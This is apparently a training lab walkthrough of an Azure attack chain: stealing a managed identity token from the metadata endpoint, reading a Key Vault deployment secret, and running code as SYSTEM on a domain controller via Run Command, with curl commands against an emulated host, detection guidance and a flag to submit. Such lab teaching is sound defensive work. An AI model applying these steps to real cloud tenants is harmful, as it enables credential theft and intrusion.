# Cloud Identity Path: Managed Identity to Azure Run Command

**Track:** Identity · **Level:** 2 · **Time:** 80 minutes · **Difficulty:** advanced

## Scenario

Trailline's payment portal runs on an Azure virtual machine named `web01`. The
virtual machine has a system-assigned managed identity with read access to Key
Vault. Key Vault stores a client secret for `MizanPay-Deploy`, the deployment
application used by the operations team, which holds the Virtual Machine
Contributor role across the production resource group.

You have a foothold on `web01` through a web shell. Use only the cloud
endpoints reachable from that host to see how far the managed identity reaches:
obtain a token, read the deployment secret, exchange it for an Azure Resource
Manager token, and run a script as SYSTEM on `dc01`. Recover the assessment
token and record the timeline and detection rules for the incident report.

This is a safe, simulated target. The cloud endpoints are emulated in the lab
container with fictional training data.

## Your objectives

- Request an instance metadata token from the compromised workload and name
  the resource it is scoped to.
- Read a Key Vault secret with the managed identity token and identify the
  deployment client secret.
- Exchange the client secret for an Azure Resource Manager token through the
  OAuth client-credentials grant.
- Run a command as SYSTEM on a virtual machine through Azure Run Command and
  rewrite a Custom Script Extension.
- Recommend least-privilege identity, role, Key Vault, and PIM controls with
  detection queries for each step.

## Background and approach

Azure virtual machines expose an instance metadata service (IMDS) at
`169.254.169.254`. Any process on the host that can reach it can request a
token for the VM's managed identity, and the service requires the
`Metadata: true` header to block simple server-side request forgery.

Key Vault stores secrets for the managed identity. If the identity can read a
deployment application's client secret, the attacker can authenticate as that
application. The application's Azure RBAC role then decides what the attacker
can do — here, Virtual Machine Contributor allows Azure Run Command and
Custom Script Extension writes, which execute as SYSTEM inside the guest.

The lab exposes one host on port 8080 that emulates the metadata endpoint, Key
Vault, the OAuth token endpoint, Azure Resource Manager Run Command, the
Custom Script Extension endpoint, and an incident log.

## Walkthrough

### Step 1: Request a Key Vault token from the metadata endpoint

The endpoint requires the `Metadata: true` header (without it, the response is
`400`):

```bash
curl -s -H 'Metadata: true' \
  'http://web01-cloud.lab:8080/metadata/identity/oauth2/token?resource=https://vault.azure.net'
```

Copy the `access_token` value.

### Step 2: Read the deployment client secret

```bash
curl -s -H 'Authorization: Bearer <key-vault-token>' \
  http://web01-cloud.lab:8080/keyvault/secrets/mizanpay-deploy-client-secret
```

The response contains the secret value for the deployment app. Listing secrets
is at `/keyvault/secrets`.

### Step 3: Exchange the secret for an ARM token

```bash
curl -s -X POST \
  -d 'grant_type=client_credentials&client_id=782c556c-af34-415b-be50-660359cdeb8d&client_secret=<secret>&scope=https://management.azure.com/.default' \
  http://web01-cloud.lab:8080/oauth2/token
```

The response contains the ARM bearer token for `MizanPay-Deploy`.

### Step 4: Run a script as SYSTEM on dc01

```bash
curl -s -X POST -H 'Authorization: Bearer <arm-token>' \
  --data-urlencode 'script=whoami' \
  http://web01-cloud.lab:8080/arm/vms/dc01/runCommand
```

The output shows `NT AUTHORITY\SYSTEM`. Run another script that reads
`C:/Windows/Temp/flag.txt` (the lab accepts `C:\Windows\Temp\flag.txt`) to
recover the assessment token (`OCR{...}`).

### Step 5: Rewrite the Custom Script Extension and review the log

```bash
curl -s -X POST -H 'Authorization: Bearer <arm-token>' \
  --data-urlencode 'commandToExecute=whoami' \
  http://web01-cloud.lab:8080/arm/vms/dc01/extensions/mzc-bootstrap

curl -s http://web01-cloud.lab:8080/logs/incident
```

The log shows Key Vault `SecretList`/`SecretGet` by the VM identity, the Run
Command operations, the Custom Script Extension write, and a password-grant
sign-in from the internal network.

## Defensive takeaways and detection

- **Least privilege for the managed identity:** the web server's identity
  should not read deployment credentials. Grant only the specific Key Vault
  secrets the workload needs, or use workload identity federation instead of
  stored client secrets.
- **Scope the deployment application:** Virtual Machine Contributor across a
  resource group is enough to run code on every VM in it. Scope roles to
  specific resources and operations, and require PIM activation with approval
  for privileged roles.
- **Detect the pattern:** alert on Key Vault `SecretGet`/`SecretList` by VM
  identities outside their baseline; on
  `MICROSOFT.COMPUTE/VIRTUALMACHINES/RUNCOMMAND/ACTION` and `EXTENSIONS/WRITE`
  operations from unexpected callers or IP addresses; and on client-credential
  or password grants from unusual locations.

## Report questions

1. Which response proved the web server's managed identity could read the
   deployment client secret?
2. How did one Key Vault secret turn into SYSTEM execution on a domain
   controller?
3. What does the evidence not prove about which other virtual machines or
   secrets were accessed?
4. Which role assignment and Key Vault permission would have stopped the chain
   at the first step?
5. What Azure Activity or Key Vault log signal would you record before
   escalating?

## Submit the flag

Enter the `OCR{...}` value recovered from the Run Command output into the
exercise flag box, and submit your timeline and two detection queries: one for
Key Vault secret access by a VM identity and one for Run Command or extension
writes.
